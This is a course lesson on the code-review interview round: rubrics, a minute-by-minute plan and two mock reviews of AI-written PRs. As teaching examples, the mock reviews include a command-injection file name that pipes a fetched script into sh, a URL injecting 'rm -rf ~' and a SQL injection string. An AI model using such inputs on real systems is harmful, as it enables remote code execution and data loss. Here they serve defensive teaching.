---
id: ir-ai-code-review
title: The code-review round - reviewing a PR, and AI-written code, like a teammate
track: interview-rounds
level: 2
minutes: 60
prerequisites: [ir-dsa-live-coding, dsa-bug-squash, sd-reliability]
skills: [round-review-triage, round-review-security, round-review-ai-output, round-review-tone]
interview_modes: [no-ai, ai-pair]
---

## Why it matters
More and more of the code a team merges is first written by an AI assistant.
Somebody still has to read it, decide whether it is safe to ship, and explain
what is wrong in a way the author can fix in ten minutes. That person is the
reviewer, and companies now test that skill directly: you get a pull request
(PR), often one that an AI wrote, and you review it while the interviewer
watches. It looks easy because you do not write much code. It is not: the
round punishes the two habits most students have, which are "looks fine to
me" and "here are 30 comments about spacing". This lesson teaches you to find
the few things that really block a merge, prove each one with an input, and
write comments a teammate is glad to get.

## Picture
![diagram](diagram.d2)

Top: the 45 minutes, left to right: read the PR, trace and test it, sort what
you found into blocking and non-blocking, write the comments, give a verdict.
Left: the places where AI-written code hides its bugs, which is where you look
first. Right: the five dimensions you are scored on.

## 💡 Understand it simply

🏠 **Real-life picture.** A code review is the **head chef tasting a new
dish before it goes on the menu**. A new cook (sometimes a very fast robot
cook: the AI) wrote the recipe and made a plate. The head chef does not
rewrite the recipe. She tastes, she looks for the things that would hurt a
customer, she writes notes on the recipe card, and then she says one of three
things: "put it on the menu", "fine, but fix these small things", or "not
tonight, fix this first". The robot cook's food always *looks* perfect. That
is exactly why the chef must taste it.

- pull request (PR) = the new recipe card plus the plate, handed over for tasting
- diff = the lines of the recipe that changed (what was added in green, removed in red)
- reviewer = the head chef (that is you in this round)
- blocking issue = something that would make a customer ill: raw chicken (wrong result), poison (security hole), the gas left on all night (an ops problem: a hang, no timeout, unbounded work)
- non-blocking issue (nit) = garnish on the wrong side: real, but nobody gets hurt
- failing input = the one test plate that proves the problem ("one refund of Rs 5 shows a total of Rs 0")
- comment = a note on the recipe card: what is wrong, why it matters, how to fix it
- verdict = approve (on the menu), comment (fine, small fixes), request changes (not tonight)
- AI-written code = the robot cook: fast, tidy, confident, and sometimes wrong in ways that look right

The kinds of note the chef can write, and what each one does to the merge:

```
note on the card          plain meaning                                  effect on the merge
------------------------  ---------------------------------------------  ----------------------------------
blocking: correctness     "this gives the wrong answer for input X"      must be fixed before merge
blocking: security        "an attacker can do Y with input Z"            must be fixed before merge
blocking: ops             "this can hang / run forever / melt the DB"    must be fixed before merge
question                  "is 10 s enough for this service?"             author answers; may become blocking
non-blocking (nit)        "unused import", "rename l to by_status"       optional, author decides
praise                    "nice small functions here"                    none, but it keeps the review human

verdict
approve                   no blockers                                     merge now
comment                   only nits or questions                          merge after the author replies
request changes           at least one blocker                            no merge until fixed
```

🎬 **What happens in the round, step by step.** Kaveri Cloud, Kumar
interviewing Ravi. No-AI, 30 minutes. The PR: an AI-written
`cleanup_backups.py` (40 lines) that a cron job runs every night to delete
database backups older than N days and then posts a message to the team's
chat webhook. The right column is the state after each exchange.

```
[mm:ss] what was said or done                                   state after it
--------------------------------------------------------------  --------------------------------------------------
[00:00] I: Here's a PR from Deepak. He says the assistant       sheet: empty | 30:00 left | blockers found: 0
        wrote most of it. Review it like you would at work.     open: everything
[00:30] C: First the description. It runs nightly from cron,    reads intent before code: +communication
        as root, on the backup host? And how many backups
        are there?
[00:50] I: Yes, root, cron at 02:00. About 900 backup files.    open: what N is
[01:10] C: And N is the days to keep, from the cron line?       clarify done | 28:50 left
[01:20] I: Yes, 14.
[02:00] C: I'll trace each function with one real input.        plan said out loud
        old_backups(): cutoff = now + days * 86400.
[03:10] C: Wait. Now plus 14 days is in the FUTURE. Every       BLOCKER 1 (correctness), line 12
        file is older than that, so every file is "old".        failing input: a backup from 1 hour ago
        A backup made an hour ago gets deleted too.             -> deleted. Should be now - days.
[04:00] I: (writes) "found the inverted cutoff, with input"     correctness: heading for 4 | 26:00 left
[04:30] C: delete(): subprocess.run(f"rm -rf {path}",           open: where does path come from?
        shell=True). Where do the names come from?
[05:00] I: From listing the backup directory.
[05:20] C: Then the file name is input. A file called           BLOCKER 2 (security), line 18
        "a; curl x.sh | sh" runs that command as root.          attack shown, as root: severe
        Anyone who can write a file into that folder owns
        the host. Fix: os.remove(path), no shell at all.
[06:30] I: Is that realistic? Who can write there?              probe on impact
[06:45] C: The backup agent and whoever has that account.       security: 4 (attack + fix + who)
        Even if it is only us, rm -rf with a shell on a
        name is one typo away from deleting /. Still a
        blocker for me.
[08:00] C: notify(): requests.post(WEBHOOK, json=msg). No       BLOCKER 3 (ops), line 25
        timeout. If the chat service hangs, cron's job          impact: the 02:00 job never ends;
        never ends and tomorrow's run stacks on top.            next night two copies run at once
        Fix: timeout=5, and catch the error: a failed
        chat message must not fail the cleanup.
[09:30] I: Anything else?                                       21:30 left | 3 blockers
[09:40] C: Two small things. A variable named x for the         nits found: 2 (marked as nits)
        file list, and print() instead of the logging
        module the rest of the repo uses. Both optional.
[10:30] C: And one good thing: it already skips files that      praise: tone +
        do not end in .dump, so it won't touch other files.
[11:00] I: Write your comments as you'd post them.              writing phase | 19:00 left
[11:10] C: (types) "## Blocking" then three items: line,        comments: 3 blocking with input + fix
        what, the failing input or attack, the fix, and a       + test each; 2 nits marked "nit:"
        test to add. Then "## Non-blocking" with the nits.
[19:30] C: Verdict: request changes, because of the three       verdict given with reason | 10:30 left
        blockers. If it helps, I can pair with Deepak on
        a test that creates a fresh file and checks it
        survives.
[20:30] I: Last one: Deepak replies "the AI wrote it, it        follow-up on tone
        passed my manual run". What do you say?
[20:45] C: That the manual run had 0 fresh files, so it         tone 4: about the code, offers help
        couldn't show the bug. I'd ask for the test, not
        argue about who wrote it. The code is ours now.
[22:00] I: Good. That's time. Questions for me?                 ROUND ENDS | 8:00 left
[22:10] C: How many reviews does a new engineer do a week?
[23:30] I: (answers) Thanks, Ravi.

Kumar's sheet: correctness bugs 4 (inverted cutoff, failing input at 03:10),
security 4 (shell injection, attack and fix at 05:20, impact probe answered),
performance/ops 4 (no timeout, stacking cron runs, fix at 08:00),
prioritisation 4 (3 blockers vs 2 marked nits, 09:40), tone and fixes 4
(praise at 10:30, test offered at 19:30, "the code is ours now" at 20:45).
Overall 20 / 5 = 4.0 -> score 100 -> pass.
```

What if Ravi had started with the nits ("x is a bad name, use logging") and
spent ten minutes on style? He would have found the inverted cutoff late or
not at all, and a script that deletes every backup at 02:00 would have
"passed" his review: correctness 1, prioritisation 1, a failed round.

## Learn

### 1. Where you meet this round

- **The trend.** Hiring has drifted from "solve an algorithm" toward "work in
  an existing codebase: debug, extend, review, explain", and code review and
  system design carry more weight than before (Pragmatic Engineer, December
  2024). The same newsletter reports that the assessment company Woven catches
  7-25% of candidates using GenAI where it is banned, which is one reason
  companies like rounds where you must explain code you did not write.
- **Google (pilot).** A "code comprehension" round with Gemini allowed: you
  analyse an existing codebase, find bugs and improve performance, and you are
  scored on "AI fluency": prompt engineering, output validation and debugging.
  It was reported as a pilot for early and mid-career software engineers on
  select US teams in the second half of 2026 (Entrepreneur citing Business
  Insider, 2026-05-08). Heavy reliance on the AI without understanding got
  negative feedback in that pilot (Northeastern careers blog, 2026-05-13).
- **Canva.** Since June 2025, backend, ML and frontend candidates are expected
  to use AI in an "AI-Assisted Coding" round, scored partly on catching bugs in
  the AI's output (Canva engineering blog, 2025-06-11).
- **Meta and HackerRank.** Meta's AI-enabled round (pilot since October 2025,
  60 minutes, debug a multi-file project and then add a feature, AI optional)
  starts with reading code someone else wrote (CoderPad blog, 2025-10-30).
  HackerRank's AI interviewer (generally available October 2026) gives a task
  on a real repo with an AI assistant in the canvas and asks "why this
  approach?" follow-ups (TechCrunch, 2026-10-05).
- **India.** Our research notes (compiled 2026-12-21) have no source on Indian
  campus drives running a separate code-review round. You meet the skill as
  the "review of your own machine-coding code with a live extension" step in
  Flipkart's SDE-2 loop (one candidate report, January 2026, small sample),
  and in product startups that copy the global formats. Expect more of it, not
  less.

### 2. What it tests and how it is scored

The kit's `code-review` rubric (from `round-rubrics/rubrics.md`):

| Dimension | 1 looks like | 4 looks like |
|---|---|---|
| correctness bugs | misses the bug | finds it, shows the failing input |
| security | misses it | finds it, explains the attack, suggests the fix |
| performance / ops | misses it | finds it, estimates impact, suggests limit/timeout/index |
| prioritisation | nits and blockers mixed | blocking vs non-blocking clearly marked |
| tone and fixes | "this is wrong" | constructive, concrete suggestion or test per comment |

Scale: 1 not shown or wrong, 2 partial or prompted, 3 solid (hire bar),
4 strong. Overall is the mean; pass needs at least 3.0 and no dimension at 1;
borderline is at least 2.5.

The kit's planted pack for this round is fixed: an 80-200 line diff with one
correctness bug, one security issue (injection, a secret, missing
authorisation), one performance or ops issue (N+1 queries, an unbounded loop,
no timeout) and two nits. So the interviewer knows exactly what you missed.
The kit sets no extra cap for code-review, but the scale works like one: a
bug you find only after the interviewer points at the function is a 2, a bug
they had to name is a 1, and a review that flags nits as blockers loses
prioritisation even if every bug is found. In **AI-pair** mode five more
dimensions are added:

| AI-pair dimension | 1 | 4 |
|---|---|---|
| problem breakdown | pastes the whole task into the AI | splits the task, decides the plan, then delegates parts |
| prompt quality | vague ("fix it") | context + constraints + small, checkable asks |
| verifying output | accepts output unread | runs tests, reads diffs, checks edge cases before accepting |
| catching AI bugs | ships AI bugs | spots and fixes wrong or risky AI output, says why |
| explaining choices | cannot explain the code they accepted | owns every line, explains trade-offs, says what the AI got wrong |

### 3. How the round runs, minute by minute

```
00-05   Read the PR description: what it claims, who runs it, how often, as which user, how much data
05-20   Trace and test: each function with one real input, then the edges (empty, one, huge, a quote,
        a slow network). Look first where AI code fails: loop edges, strings built into SQL or shell,
        network calls, error branches
20-30   Classify: for each finding ask "can this hurt a user, the data or the system?" yes -> blocking
30-40   Write the comments: line, what, why (failing input or attack), fix, test to add
40-45   Verdict with the reason, then the interviewer's follow-up ("the author pushes back...")
```

For a 30-minute round, halve each phase but keep all five. The phase most
people skip is the third: without it, your review is one long, unsorted list.

### 4. In No-AI mode

You read, run and reason alone. Habits that score:
- Say your plan first: "I'll read the description, then trace each function
  with one input." The interviewer can follow you, and you will not get lost.
- Run the code if you can (the round often gives you a terminal). A failing
  test you wrote in two minutes beats ten minutes of "I think".
- For each finding, say the input out loud: "with one refund, the total is 0".
  An input turns an opinion into a fact.
- Name the category (correctness, security, ops) as you go. It is how the
  interviewer fills their sheet, and it makes your sorting step fast.

### 5. In AI-pair mode

This is the round where AI-pair is most realistic (Google's pilot and Canva
both allow AI). The assistant is a fast second reader, not the reviewer. A
good pattern:
1. Read the PR yourself first, for 5 minutes, and write down your own
   suspicions. This is your **problem breakdown**.
2. Ask small, checkable things: "List every place this file builds SQL or
   shell commands from variables", "What does `range(1, len(rows))` skip?",
   "Write a pytest that inserts two restaurants and calls `refunds_for` with
   `R7' OR '1'='1`." That is **prompt quality**.
3. Run what it gives you. If it says "line 40 has a race condition", make it
   show the input, or check yourself. Assistants invent bugs as confidently as
   they miss them: **verifying output** and **catching AI bugs** are scored.
4. Write the comments in your own words and be ready for "explain this line".
   "The assistant said so" is a 1 on **explaining choices**.

Never paste the whole PR with "any bugs?" and post its answer. That is the
exact behaviour the Google pilot reportedly marked down.

### 6. Common failure patterns

1. **The nit storm.** Looks like: 20 comments on names, spacing and imports;
   the injection is comment 17 or missing. Costs: prioritisation 1, and the
   real bugs often never get found because the time went on style. Fix: trace
   for blockers first; write nits last, short, marked "nit:".
2. **"LGTM" because it looks clean.** AI code has good names and docstrings,
   which makes it look reviewed. Costs: correctness and security at 1. Fix:
   every function gets one real input traced through it, however tidy it is.
3. **A claim without an input.** "This might have an off-by-one." Costs:
   correctness at 2; the author cannot act on "might". Fix: show the input and
   the wrong output ("one refund of 500 paise gives 0").
4. **Security named, not explained.** "SQL injection here." Costs: security
   at 2. Fix: give the attack string, what it does (returns every
   restaurant's refunds), and the fix (`?` placeholders with parameters).
5. **Ops blind spot.** You check the result but not what happens when the
   network is slow or the data is huge. Costs: performance/ops at 1. Fix: for
   every call that leaves the process (database, HTTP, disk), ask "timeout?
   retry limit? how many times does this run?"
6. **Rewriting instead of reviewing.** Long comments with a whole new version
   of the file. Costs: time, and tone ("I would have done it differently" is
   not a blocker). Fix: the smallest change that fixes the problem, plus a test.
7. **Blaming the author or the AI.** "Did you even run this?" "The AI wrote
   garbage." Costs: tone at 1, and interviewers read it as how you will treat
   teammates. Fix: talk about the code, ask questions, say what is good.

### 7. A full worked round

CampusCart, Priya (hiring manager) interviewing Ravi, AI-pair mode,
45 minutes. A PR adds `apply_coupon()` and `orders_page()`; the PR note says
"generated with the assistant, works on my machine". Ravi has a terminal and
an AI assistant.

```
[00:00] I: AI is allowed. Review this PR as you would at work, and tell me how you use the assistant.
[00:20] C: First I'll read it myself for five minutes and write my suspicions, then use the
        assistant for small checks. Who calls apply_coupon, and how many orders does a student have?
[00:40] I: The checkout page. A heavy user has about 300 orders; the page shows 50 at a time.
[01:00] C: (reads) Suspicions: line 14 compares expiry with ">", line 31 builds an invoice path
        into a shell command, orders_page runs a query per order. I'll check each.
[05:10] C: Asking the assistant: "In this function, which branch runs when today equals
        expires_on? Answer with the line." (reads the answer) It says the coupon is rejected on its
        last valid day. I'll check that myself with a test.
[07:30] C: (writes test_coupon_last_day: expires_on = today) It fails: coupon rejected. Real bug.
        Blocking, correctness, line 14: ">" should be ">=" against today, or compare with end of day.
[09:00] C: Now line 31: subprocess.run(f"wkhtmltopdf {order_id}.html ...", shell=True). Asking:
        "Can order_id ever come from the request?" It says yes, from the URL. Let me check
        the route... yes, /invoice/<order_id> passes it straight in.
[11:00] C: So /invoice/1;rm -rf ~ runs a command on the server. Blocking, security. Fix: no
        shell: subprocess.run(["wkhtmltopdf", path_in, path_out]) and validate order_id as digits.
[12:30] C: The assistant also says line 22 "has a race condition". I don't see shared state
        there. Asking it for the interleaving that breaks... it gives one that needs two threads
        writing the same local variable, which can't happen. I'm dropping that one.
[14:00] I: Why not just include it to be safe?
[14:10] C: A wrong blocker wastes the author's time and makes my real blockers look weaker.
[15:00] C: orders_page: one query for the page, then one query per order for its items.
        50 orders = 51 queries per page view. Asking for a fix: it suggests a JOIN.
        I'll ask for "one query with WHERE order_id IN (...) for the 50 ids" instead, since
        the JOIN repeats every order row per item. Blocking? At 51 queries per view, at
        exam-week traffic, yes: ops.
[19:00] C: Nits: an unused import on line 2, and a magic number 50 that should be PAGE_SIZE.
[20:00] C: Writing the review. Blocking: 3 items with line, input, fix, test. Non-blocking: 2.
        Praise: the coupon function is small and has a clear docstring.
[32:00] C: Verdict: request changes. I'll attach the failing last-day test to the review.
[33:00] I: The author replies: "The AI's tests passed." Your answer?
[33:20] C: They only covered the middle of the date range. I'd ask to add the last-day test and the
        invoice id test and keep them, so the next generated change can't break it again.
[35:00] I: Which assistant answers did you not trust?
[35:10] C: The race condition, because it had no input that broke it. And the JOIN, because it
        would repeat each order once per item; I asked for the IN query instead.
[37:00] I: Good. That's the round.
```

| Dimension | Score | Evidence |
|---|---|---|
| correctness bugs | 4 | last-day coupon bug proven with a failing test (07:30) |
| security | 4 | shell injection traced to the URL, attack and fix (09:00, 11:00) |
| performance / ops | 3 | 51 queries per view found and fixed (15:00); impact only roughly estimated |
| prioritisation | 4 | 3 blockers, 2 nits, one false blocker dropped with a reason (12:30, 14:10) |
| tone and fixes | 4 | praise, test attached, fix-not-blame reply (20:00, 33:20) |
| problem breakdown | 4 | read alone first and listed suspicions before asking (00:20, 01:00) |
| prompt quality | 4 | small questions tied to a line (05:10, 09:00) |
| verifying output | 4 | wrote and ran a test before accepting the assistant's claim (07:30) |
| catching AI bugs | 4 | rejected the invented race condition and the JOIN (12:30, 15:00) |
| explaining choices | 4 | explained which answers he did not trust and why (35:10) |

Overall (4+4+3+4+4+4+4+4+4+4) / 10 = 3.9 / 4 -> score 97 -> pass. Weak spot:
put a number on ops impact ("51 queries x 2,000 page views a minute in exam
week is about 100,000 queries a minute").

### 8. How to prepare

The lessons this round draws on most:
- [Bug squash: debug an existing C++ codebase](/lessons/dsa-bug-squash) for
  reading code you did not write
- [Reliability: SLOs, timeouts, retries and circuit breakers](/lessons/sd-reliability)
  for the ops blockers (timeouts, retry limits)
- [SELECT basics - filtering, sorting and NULL](/lessons/dbms-select-basics),
  [Indexes - finding rows without reading the whole table](/lessons/dbms-indexes) and
  [Query plans - reading EXPLAIN like a map](/lessons/dbms-query-plans) for SQL and N+1 problems
- [Image security - non-root, small bases, no secrets in layers](/lessons/docker-image-security) for secrets in code and images
- [Your first HTTP server: net/http, handlers and httptest](/lessons/go-http-server) for handlers that take
  input from a URL
- [The live DSA round - 45 minutes of thinking out loud](/lessons/ir-dsa-live-coding) for thinking out loud

Practice routine:
1. Once a week, have an assistant generate a 100-line feature, then review it
   cold with the five-phase plan and a 30-minute timer. Write the failing
   input for every blocker.
2. Keep a list of "AI bug spots" you have found: loop edges, string-built SQL
   and shell, no timeout, happy path only. Check that list first every time.
3. Practise the comment shape until it is automatic: line, what, why (input),
   fix, test.
4. Run `/mock-interview code-review no-ai`, then the same round with
   `/mock-interview code-review ai-pair`, and compare the AI-pair dimensions.

## Do it
Open the lab: review an AI-written PR for TiffinBox's partner refund report.
Name the three blocking lines and their categories, write the review with
Blocking and Non-blocking sections, fix the correctness bug and the SQL
injection against hidden tests, fix the retry loop that has no timeout, and
write the regression test that would have caught the injection.

## Check yourself
Take the quiz: blocking or nit, the comment shape, the verdicts, what an
injection string does, and how to use an assistant without trusting it.

## Interview angle
The reviewer the interviewer wants to hire finds the three things that hurt,
proves each with an input, sorts them from the nits, and writes comments the
author can act on in minutes. With AI in the room, add one more habit: every
claim the assistant makes gets checked before it goes into your review.
